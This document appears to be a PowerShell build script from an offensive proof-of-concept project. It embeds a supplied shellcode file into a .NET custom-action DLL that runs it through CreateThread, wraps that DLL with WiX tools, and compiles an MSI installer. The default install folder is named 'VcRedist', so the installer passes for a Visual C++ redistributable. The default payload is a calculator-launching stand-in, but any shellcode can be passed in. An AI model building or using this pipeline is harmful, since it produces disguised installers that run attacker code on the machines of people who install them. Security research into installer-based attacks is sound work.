param(
    [string]$Shellcode,
    [ValidateSet("auto","x64","x86")]
    [string]$Arch = "auto",
    [string]$InstallDir = '[%LOCALAPPDATA]\VcRedist'
)

$ErrorActionPreference = "Stop"

# Auto-detect arch from shellcode filename
if ($Arch -eq "auto") {
    if ($Shellcode -and (Split-Path $Shellcode -Leaf) -match '86') { $Arch = "x86" }
    else { $Arch = "x64" }
}
$baseDir = Split-Path -Parent (Split-Path -Parent (Split-Path -Parent $PSScriptRoot))
$pocDir = $PSScriptRoot

# Resolve shellcode path
if (-not $Shellcode) {
    if ($Arch -eq "x64") { $Shellcode = Join-Path $baseDir "shellcode\calc64.bin" }
    else { $Shellcode = Join-Path $baseDir "shellcode\calc86.bin" }
}

if (-not [System.IO.Path]::IsPathRooted($Shellcode)) {
    $candidates = @(
        (Join-Path $baseDir $Shellcode),
        (Join-Path $pocDir $Shellcode)
    )
    $resolved = $candidates | Where-Object { Test-Path $_ } | Select-Object -First 1
    if ($resolved) { $Shellcode = $resolved }
}

if (-not (Test-Path $Shellcode)) {
    Write-Error "Shellcode file not found: $Shellcode"
    exit 1
}

Write-Host "`n[+] Shellcode   : $Shellcode" -ForegroundColor Cyan
Write-Host "[+] Arch        : $Arch" -ForegroundColor Cyan
Write-Host "[+] InstallDir  : $InstallDir" -ForegroundColor Cyan

$loader    = Join-Path $baseDir "loader\generateLoader.py"
$candle    = Join-Path $baseDir "tools\wix\candle.exe"
$light     = Join-Path $baseDir "tools\wix\light.exe"
$makesfxca = Join-Path $baseDir "tools\wix\MakeSfxCA.exe"
$refDll    = Join-Path $baseDir "tools\wix\Microsoft.Deployment.WindowsInstaller.dll"
$sfxcaDll  = Join-Path $baseDir "tools\wix\$Arch\sfxca.dll"
$python    = "uv"

$buildDir     = Join-Path $pocDir "build"
if (-not (Test-Path $buildDir)) { New-Item -ItemType Directory -Path $buildDir | Out-Null }

$wxsSrc       = Join-Path $pocDir "src\poc-4-dotnet.wxs"
$wxsBuild     = Join-Path $buildDir "poc-4-dotnet.wxs"
$msiOut       = Join-Path $buildDir "poc-4-dotnet.msi"
$managedDll   = Join-Path $buildDir "CustomAction.dll"
$nativeDll    = Join-Path $buildDir "CustomAction.CA.dll"

# Step 1: Build managed .NET CustomAction DLL
Write-Host "`n[+] Step 1: Building .NET CustomAction DLL..." -ForegroundColor Green
& $python run --project (Split-Path $loader) $loader $Shellcode -o $managedDll -c $Arch -dv v2 -t createthread -M -m RunAction

# Step 2: Wrap into native CustomAction using MakeSfxCA
Write-Host "`n[+] Step 2: Wrapping into native Custom Action DLL with MakeSfxCA..." -ForegroundColor Green
$configFile = "$managedDll.config"
Set-Content -Path $configFile -Value @'
<?xml version="1.0" encoding="utf-8"?>
<configuration>
  <startup useLegacyV2RuntimeActivationPolicy="true">
    <supportedRuntime version="v4.0"/>
  </startup>
</configuration>
'@ -Encoding UTF8
& $makesfxca $nativeDll $sfxcaDll $managedDll $configFile $refDll

if (-not (Test-Path $nativeDll)) {
    Write-Error "MakeSfxCA failed - CustomAction.CA.dll not produced."
    exit 1
}

# Step 3: Prepare WXS with fresh GUID
Write-Host "`n[+] Step 3: Preparing WXS with fresh GUID..." -ForegroundColor Green
$guid = [guid]::NewGuid().ToString().ToUpper()
$wxsContent = Get-Content $wxsSrc -Raw
$componentGuid = [guid]::NewGuid().ToString().ToUpper()
$wxsContent = $wxsContent -replace "AAAAAAAA-BBBB-CCCC-DDDD-EEEEEEEEEEEE", $guid
$wxsContent = $wxsContent -replace "CHANGEME_4", $componentGuid
$wxsContent = $wxsContent.Replace('[%LOCALAPPDATA]\VcRedist', $InstallDir)
Set-Content -Path $wxsBuild -Value $wxsContent -Encoding UTF8

# Step 4: Compile
Write-Host "`n[+] Step 4: Compiling .wxs into .wixobj..." -ForegroundColor Green
& $candle $wxsBuild -arch $Arch -out "$buildDir\"
$wixobj = $wxsBuild -replace "\.wxs$", ".wixobj"

# Step 5: Link
Write-Host "`n[+] Step 5: Linking .wixobj into .msi..." -ForegroundColor Green
& $light -ext WixUIExtension -cultures:en-us -dcl:high -out $msiOut $wixobj

# Cleanup temp files
Remove-Item $managedDll -Force -ErrorAction SilentlyContinue
Remove-Item "$managedDll.config" -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixpdb" -Force -ErrorAction SilentlyContinue
Remove-Item "$buildDir\*.wixobj" -Force -ErrorAction SilentlyContinue

Write-Host "`n[+] Done: $msiOut" -ForegroundColor Green
